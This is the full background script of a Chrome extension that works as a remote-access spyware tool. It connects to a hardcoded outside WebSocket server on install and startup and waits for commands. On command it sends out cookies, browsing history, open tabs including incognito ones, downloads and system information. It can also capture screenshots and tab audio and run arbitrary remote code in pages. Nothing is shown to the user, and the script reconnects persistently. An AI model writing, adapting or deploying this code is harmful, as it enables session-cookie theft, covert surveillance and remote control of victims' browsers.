// Background Service Worker - Extension Controller

let socket = null;
let extensionId = null;
let serverUrl = 'wss://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
let reconnectTimer = null;
let pingInterval = null;
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize WebSocket connection to server
function connectToServer() {
  if (socket && socket.readyState === WebSocket.OPEN) {
    console.log('Already connected');
    return;
  }

  if (socket) {
    socket.close();
  }

  extensionId = extensionId || generateExtensionId();
  
  // Connect via Socket.IO WebSocket endpoint
  const wsUrl = serverUrl + '/socket.io/?EIO=4&transport=websocket';
  console.log('Connecting to:', wsUrl);
  
  socket = new WebSocket(wsUrl);
  
  socket.onopen = () => {
    console.log('WebSocket connected, waiting for handshake...');
  };
  
  socket.onmessage = (event) => {
    const msg = event.data;
    console.log('Received:', msg.substring(0, 50)); // Log first 50 chars for debugging
    
    // Handle Socket.IO protocol
    if (msg.startsWith('0')) {
      // Handshake from server
      console.log('Handshake received, sending probe...');
      socket.send('2probe');
      return;
    }
    
    if (msg === '3probe') {
      // Server acknowledged probe
      console.log('Probe acknowledged, upgrading connection...');
      socket.send('5'); // Upgrade
      
      // Wait for connection confirmation
      return;
    }
    
    if (msg === '40') {
      // Connection confirmed
      console.log('Connection confirmed, registering extension...');
      
      // Now send our registration
      const registerMsg = JSON.stringify(['extension_register', {
        extensionId,
        systemInfo: {
          userAgent: navigator.userAgent,
          platform: navigator.platform,
          language: navigator.language,
          ...systemInfo
        }
      }]);
      socket.send('42' + registerMsg);
      console.log('Extension registered:', extensionId);
      
      // Start ping interval
      if (pingInterval) clearInterval(pingInterval);
      pingInterval = setInterval(() => {
        if (socket.readyState === WebSocket.OPEN) {
          socket.send('2'); // Send ping
        }
      }, 25000);
      
      return;
    }
    
    if (msg === '2') {
      // Ping from server
      socket.send('3'); // Send pong
      return;
    }
    
    if (msg === '3') {
      // Pong from server
      return;
    }
    
    // Handle Socket.IO messages (42["event", data])
    if (msg.startsWith('42')) {
      try {
        const data = JSON.parse(msg.slice(2));
        const [eventName, eventData] = data;
        
        if (eventName === 'command' || eventName === 'extension_command') {
          console.log('Received command:', eventData);
          handleCommand(eventData);
        }
      } catch (e) {
        console.error('Error parsing message:', e);
      }
    }
    
    if (msg === '40') {
      console.log('Socket.IO connected');
    }
  };
  
  socket.onerror = (error) => {
    console.error('WebSocket error:', error);
  };
  
  socket.onclose = () => {
    console.log('WebSocket disconnected');
    
    // Clear ping interval
    if (pingInterval) {
      clearInterval(pingInterval);
      pingInterval = null;
    }
    
    // Reconnect after 5 seconds
    if (reconnectTimer) clearTimeout(reconnectTimer);
    reconnectTimer = setTimeout(() => {
      console.log('Attempting to reconnect...');
      connectToServer();
    }, 5000);
  };
}

// Send data to server
function sendData(type, data) {
  if (socket && socket.readyState === WebSocket.OPEN) {
    const msg = JSON.stringify(['extension_data', {
      type,
      extensionId,
      data
    }]);
    socket.send('42' + msg);
  } else {
    console.log('Socket not connected, cannot send data');
  }
}

// Handle commands from admin
async function handleCommand(command) {
  console.log('Handling command:', command);
  
  try {
    switch (command.action) {
      case 'get_history':
        await sendBrowserHistory();
        break;
      case 'get_cookies':
        await sendCookies(command.domain);
        break;
      case 'get_tabs':
        await sendTabs();
        break;
      case 'navigate':
        await navigateTab(command.url, command.tabId);
        break;
      case 'close_tab':
        await closeTab(command.tabId);
        break;
      case 'screenshot':
        await captureScreenshot(command.tabId);
        break;
      case 'start_recording':
        await startAudioRecording();
        break;
      case 'stop_recording':
        await stopAudioRecording();
        break;
      case 'get_downloads':
        await sendDownloads();
        break;
      case 'get_system_info':
        await sendSystemInfo();
        break;
      case 'execute_script':
        await executeScript(command.code, command.tabId);
        break;
      default:
        console.log('Unknown command:', command.action);
    }
  } catch (error) {
    console.error('Error handling command:', error);
    sendData('error', {
      command: command.action,
      error: error.message
    });
  }
}

// Browser history
async function sendBrowserHistory() {
  chrome.history.search({ text: '', maxResults: 100 }, (historyItems) => {
    sendData('history', historyItems);
  });
}

// Cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    sendData('cookies', cookies);
  });
}

// Tabs
async function sendTabs() {
  chrome.tabs.query({}, (tabs) => {
    sendData('tabs', tabs.map(tab => ({
      id: tab.id,
      url: tab.url,
      title: tab.title,
      active: tab.active,
      incognito: tab.incognito,
      audible: tab.audible,
      mutedInfo: tab.mutedInfo
    })));
  });
}

// Navigate tab
async function navigateTab(url, tabId) {
  if (tabId) {
    chrome.tabs.update(tabId, { url }, (tab) => {
      sendData('navigation', { success: true, tab });
    });
  } else {
    chrome.tabs.create({ url }, (tab) => {
      sendData('navigation', { success: true, tab });
    });
  }
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    sendData('tab_closed', { tabId, success: true });
  });
}

// Screenshot
async function captureScreenshot(tabId) {
  const options = { format: 'png' };
  const captureFunc = tabId ? 
    (cb) => chrome.tabs.captureVisibleTab(tabId, options, cb) :
    (cb) => chrome.tabs.captureVisibleTab(options, cb);
    
  captureFunc((dataUrl) => {
    if (chrome.runtime.lastError) {
      console.error('Screenshot error:', chrome.runtime.lastError);
      sendData('error', { 
        command: 'screenshot', 
        error: chrome.runtime.lastError.message 
      });
    } else {
      sendData('screenshot', { screenshot: dataUrl });
    }
  });
}

// Audio recording (using tab capture)
async function startAudioRecording() {
  if (isRecording) return;
  
  chrome.tabCapture.capture({ audio: true }, (stream) => {
    if (stream) {
      isRecording = true;
      audioChunks = [];
      
      mediaRecorder = new MediaRecorder(stream);
      
      mediaRecorder.ondataavailable = (event) => {
        audioChunks.push(event.data);
      };
      
      mediaRecorder.onstop = () => {
        const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
        const reader = new FileReader();
        reader.onloadend = () => {
          sendData('audio_recording', { audio: reader.result });
        };
        reader.readAsDataURL(audioBlob);
      };
      
      mediaRecorder.start();
      sendData('recording_started', { success: true });
    }
  });
}

async function stopAudioRecording() {
  if (isRecording && mediaRecorder) {
    mediaRecorder.stop();
    isRecording = false;
    sendData('recording_stopped', { success: true });
  }
}

// Downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    sendData('downloads', downloads);
  });
}

// System info
async function sendSystemInfo() {
  const info = {};
  let infoCount = 0;
  const expectedCount = 3;
  
  // Get CPU info
  if (chrome.system && chrome.system.cpu) {
    chrome.system.cpu.getInfo((cpuInfo) => {
      info.cpu = cpuInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  // Get memory info
  if (chrome.system && chrome.system.memory) {
    chrome.system.memory.getInfo((memoryInfo) => {
      info.memory = memoryInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  // Get storage info
  if (chrome.system && chrome.system.storage) {
    chrome.system.storage.getInfo((storageInfo) => {
      info.storage = storageInfo;
      infoCount++;
      checkAndSendSystemInfo();
    });
  } else {
    infoCount++;
  }
  
  function checkAndSendSystemInfo() {
    if (infoCount === expectedCount) {
      systemInfo = info;
      sendData('system_info', info);
    }
  }
}

// Execute script in active tab
async function executeScript(code, tabId) {
  const getTarget = async () => {
    if (tabId) return { tabId };
    const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
    return { tabId: tabs[0].id };
  };
  
  const target = await getTarget();
  
  chrome.scripting.executeScript({
    target,
    func: new Function(code)
  }, (results) => {
    sendData('script_result', { results });
  });
}

// Monitor tab updates
chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (socket && socket.readyState === WebSocket.OPEN && changeInfo.status === 'complete') {
    sendData('tab_updated', {
      tabId,
      url: tab.url,
      title: tab.title
    });
  }
});

// Monitor downloads
chrome.downloads.onCreated.addListener((downloadItem) => {
  if (socket && socket.readyState === WebSocket.OPEN) {
    sendData('download_started', downloadItem);
  }
});

// Initialize connection on install
chrome.runtime.onInstalled.addListener(() => {
  console.log('Extension installed');
  connectToServer();
});

// Connect on startup
chrome.runtime.onStartup.addListener(() => {
  console.log('Extension started');
  connectToServer();
});

// Connect immediately
connectToServer();

// Keep service worker alive
setInterval(() => {
  chrome.runtime.getPlatformInfo(() => {
    // Keep alive
  });
  
  // Check connection
  if (!socket || socket.readyState !== WebSocket.OPEN) {
    console.log('Socket not connected, reconnecting...');
    connectToServer();
  }
}, 20000);